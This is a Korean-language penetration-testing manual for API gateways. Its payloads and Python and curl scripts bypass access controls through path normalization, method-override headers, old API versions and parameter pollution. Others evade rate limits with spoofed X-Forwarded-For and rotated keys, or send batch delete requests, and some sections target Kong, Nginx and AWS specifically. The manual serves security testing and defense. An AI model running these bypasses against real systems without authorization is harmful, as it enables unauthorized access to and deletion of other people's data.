# API 게이트웨이 보안 테스트 매뉴얼

## 1. 경로 정규화 우회

### 1.1 원리

```
API 게이트웨이와 백엔드 서비스의 경로 정규화 처리가 일치하지 않음

게이트웨이: /api/admin → 접근 거부
백엔드: /api/./admin → /api/admin으로 정규화 → 접근 허용

결과: 게이트웨이 접근 제어 우회
```

### 1.2 주요 Payload

```bash
# 점(.) 우회
/api/./admin
/api/admin/.
/api/./admin/.

# 이중 슬래시
/api//admin
/api///admin

# URL 인코딩
/api/%2e/admin
/api/%2e%2e/admin
/api/%2f/admin

# 세미콜론 우회 (Spring Boot)
/api/;/admin
/api/admin;/

# 백슬래시 (Windows)
/api\admin
/api\\admin

# 혼합
/api/.;/admin
/api/;./admin
/api/%2e;/admin
```

### 1.3 테스트 스크립트

```python
import requests

def test_path_normalization(base_url, protected_path):
    """경로 정규화 우회 테스트"""
    
    payloads = [
        f"{protected_path}",
        f"./{protected_path}",
        f"{protected_path}/.",
        f"/{protected_path}",
        f"//{protected_path}",
        f"/{protected_path.replace('/', '%2f')}",
        f"/{protected_path.replace('/', '%2e/')}",
        f";/{protected_path}",
        f"{protected_path};/",
        f"/.;/{protected_path}",
    ]
    
    for payload in payloads:
        url = f"{base_url}{payload}"
        r = requests.get(url)
        
        print(f"[{r.status_code}] {payload}")
        
        if r.status_code == 200:
            print(f"    [!] 우회 성공 가능성")
            print(f"    응답 길이: {len(r.text)}")

# 사용 예시
test_path_normalization("https://target.com", "/api/admin")
```

---

## 2. HTTP 메서드 덮어쓰기

### 2.1 원리

```
일부 API 게이트웨이는 요청 헤더로 HTTP 메서드 덮어쓰기를 지원함

GET /api/user/123 → 읽기 전용, 허용
DELETE /api/user/123 → 삭제, 거부

GET /api/user/123
X-HTTP-Method-Override: DELETE
→ 게이트웨이는 GET으로 보고 통과
→ 백엔드는 DELETE로 보고 삭제 실행
```

### 2.2 주요 요청 헤더

```bash
X-HTTP-Method-Override: DELETE
X-Method-Override: DELETE
X-HTTP-Method: DELETE
X-Method: DELETE
_method: DELETE
```

### 2.3 테스트 스크립트

```bash
# 메서드 덮어쓰기 테스트
curl -X GET "https://target.com/api/user/123" \
  -H "X-HTTP-Method-Override: DELETE" \
  -H "Authorization: Bearer TOKEN"

curl -X POST "https://target.com/api/user/123" \
  -H "X-Method-Override: PUT" \
  -H "Content-Type: application/json" \
  -d '{"role": "admin"}'
```

---

## 3. API 버전 롤백

### 3.1 원리

```
구버전 API에 보안 검사가 빠져 있을 수 있음

/v2/api/user → 권한 검사 있음
/v1/api/user → 권한 검사 없음(폐기되었으나 내려가지 않음)
```

### 3.2 테스트 방법

```bash
# API 버전 열거
curl "https://target.com/v1/api/user"
curl "https://target.com/v2/api/user"
curl "https://target.com/v3/api/user"
curl "https://target.com/api/v1/user"
curl "https://target.com/api/v2/user"

# 구버전 취약점 테스트
# 1. 권한 검사 누락
# 2. 입력 검증 부족
# 3. 알려진 취약점 미패치
```

### 3.3 자동화 스크립트

```python
def test_api_versions(base_url, endpoint):
    """API 버전 롤백 테스트"""
    
    versions = ["v1", "v2", "v3", "v4", "v5"]
    patterns = [
        f"/{{}}/{endpoint}",
        f"/{endpoint}/{{}}",
        f"/api/{{}}/{endpoint}",
        f"/api/{endpoint}/{{}}",
    ]
    
    for version in versions:
        for pattern in patterns:
            path = pattern.format(version)
            url = f"{base_url}{path}"
            
            r = requests.get(url)
            
            if r.status_code != 404:
                print(f"[{r.status_code}] {path}")
                
                # 권한 검사 유무 테스트
                r_unauth = requests.get(url)  # token 미포함
                if r_unauth.status_code == 200:
                    print(f"    [!] 권한 검사 없음")
```

---

## 4. 속도 제한 우회

### 4.1 X-Forwarded-For 순환

```python
import requests
import random

def bypass_rate_limit_xff(url, count=100):
    """X-Forwarded-For 순환으로 속도 제한 우회"""
    
    for i in range(count):
        # 임의 IP 생성
        fake_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        
        headers = {
            "X-Forwarded-For": fake_ip,
            "X-Real-IP": fake_ip,
            "X-Originating-IP": fake_ip,
        }
        
        r = requests.get(url, headers=headers)
        print(f"[{i+1}] {fake_ip} → {r.status_code}")
        
        if r.status_code == 429:
            print("    속도 제한이 여전히 적용됨")
            break
```

### 4.2 API Key 순환

```python
def bypass_rate_limit_keys(url, api_keys):
    """API Key 순환으로 속도 제한 우회"""
    
    for i, key in enumerate(api_keys):
        r = requests.get(url, headers={"X-API-Key": key})
        print(f"[{i+1}] Key {key[:10]}... → {r.status_code}")
```

### 4.3 엔드포인트 변형

```bash
# 같은 기능의 다른 엔드포인트에 별도의 속도 제한이 적용될 수 있음

# 엔드포인트 1
curl "https://target.com/api/search?q=test"

# 엔드포인트 2(동일 기능)
curl "https://target.com/api/v2/search?q=test"
curl "https://target.com/search?q=test"
curl "https://target.com/api/query?keyword=test"
```

---

## 5. API 문서 유출

### 5.1 주요 경로

```bash
# Swagger / OpenAPI
/swagger.json
/swagger.yaml
/openapi.json
/openapi.yaml
/api-docs
/api-docs.json
/v2/api-docs
/v3/api-docs
/swagger-ui.html
/swagger-ui/
/api/swagger.json
/api/swagger-ui.html

# GraphQL
/graphql
/graphiql
/graphql/schema
/graphql/console

# RAML
/api.raml
/raml/api.raml

# API Blueprint
/api.apib
/apiary.apib

# WADL
/application.wadl
/api/application.wadl
```

### 5.2 자동화 스캔

```bash
# ffuf 일괄 점검
ffuf -u "https://target.com/FUZZ" \
  -w api-docs-paths.txt \
  -mc 200,301,302 \
  -o api-docs-results.json

# JS 파일에서 API 문서 URL 추출
grep -rE "(swagger|openapi|api-docs)" *.js
```

### 5.3 API 문서 활용

```python
import requests
import json

def exploit_swagger(swagger_url):
    """Swagger 문서에서 모든 엔드포인트 추출"""
    
    r = requests.get(swagger_url)
    swagger = r.json()
    
    base_path = swagger.get('basePath', '')
    paths = swagger.get('paths', {})
    
    endpoints = []
    
    for path, methods in paths.items():
        for method, details in methods.items():
            endpoint = {
                'path': base_path + path,
                'method': method.upper(),
                'summary': details.get('summary', ''),
                'parameters': details.get('parameters', []),
            }
            endpoints.append(endpoint)
    
    return endpoints

# 사용 예시
endpoints = exploit_swagger("https://target.com/swagger.json")

for ep in endpoints:
    print(f"{ep['method']} {ep['path']}")
    print(f"  {ep['summary']}")
    
    # 각 엔드포인트 테스트
    # ...
```

---

## 6. 일괄 작업 남용

### 6.1 원리

```
일괄 API가 단건 제한을 우회할 수 있음

단건: POST /api/user → 속도 제한 10회/분
일괄: POST /api/users/batch → 속도 제한 10회/분, 하지만 회당 100건 처리 가능

결과: 실제로는 1000건/분 처리 가능
```

### 6.2 테스트 방법

```bash
# 일괄 엔드포인트 탐색
/api/users/batch
/api/users/bulk
/api/users/import
/api/batch
/api/bulk

# 일괄 작업 테스트
curl -X POST "https://target.com/api/users/batch" \
  -H "Content-Type: application/json" \
  -d '{
    "users": [
      {"id": 1, "action": "delete"},
      {"id": 2, "action": "delete"},
      ...
      {"id": 1000, "action": "delete"}
    ]
  }'
```

---

## 7. 파라미터 오염 (HPP)

### 7.1 원리

```
게이트웨이와 백엔드의 중복 파라미터 처리가 일치하지 않음

요청: /api/user?id=1&id=2

게이트웨이: 첫 번째 id=1 선택 → 권한 검사(본인 ID) → 통과
백엔드: 마지막 id=2 선택 → 타인 데이터 반환

결과: 권한 외 접근
```

### 7.2 테스트 방법

```bash
# 중복 파라미터
curl "https://target.com/api/user?id=MY_ID&id=VICTIM_ID"

# 배열 파라미터
curl "https://target.com/api/user?id[]=MY_ID&id[]=VICTIM_ID"

# JSON 파라미터 오염
curl -X POST "https://target.com/api/user" \
  -H "Content-Type: application/json" \
  -d '{"id": "MY_ID", "id": "VICTIM_ID"}'
```

---

## 8. Kong 특정 우회

### 8.1 경로 정규화

```bash
# Kong 경로 처리
/api/admin → 거부
/api/%61dmin → 우회(URL 디코딩)
/api/admin%2f → 우회(끝 슬래시)
```

### 8.2 플러그인 우회

```bash
# Kong 플러그인 설정 오류 가능성

# JWT 플러그인 테스트
curl "https://target.com/api/protected" \
  -H "Authorization: Bearer invalid_token"

# ACL 플러그인 테스트
curl "https://target.com/api/admin" \
  -H "X-Consumer-Groups: admin"
```

---

## 9. Nginx 특정 우회

### 9.1 merge_slashes

```bash
# Nginx merge_slashes off 설정 시
/api//admin → 슬래시 병합 안 함
/api///admin → 규칙 우회 가능
```

### 9.2 proxy_pass 설정 오류

```nginx
# 잘못된 설정
location /api/ {
    proxy_pass http://backend/;
}

# 요청: /api/../admin
# 전달: http://backend/../admin → http://backend/admin
```

---

## 10. AWS API Gateway 특정 우회

### 10.1 리소스 정책 우회

```bash
# IP 화이트리스트 테스트
curl "https://api-id.execute-api.region.amazonaws.com/prod/endpoint" \
  -H "X-Forwarded-For: 허용된 IP"
```

### 10.2 Lambda 권한 부여자 우회

```bash
# 권한 부여자 로직 테스트
curl "https://api-id.execute-api.region.amazonaws.com/prod/endpoint" \
  -H "Authorization: Bearer malformed_token"

# 에러 메시지 관찰(권한 부여 로직 유출 가능)
```

---

## 11. 테스트 도구

### Arjun (파라미터 발견)

```bash
# 설치
pip3 install arjun

# 숨겨진 파라미터 발견
arjun -u https://target.com/api/user

# 발견 가능 항목: debug=1, internal=1, admin=true
```

### Kiterunner (API 엔드포인트 발견)

```bash
# 설치
go install github.com/assetnote/kiterunner@latest

# API 엔드포인트 스캔
kr scan https://target.com -w routes.txt

# Assetnote 워드리스트 사용
kr scan https://target.com -A=apiroutes-210228
```

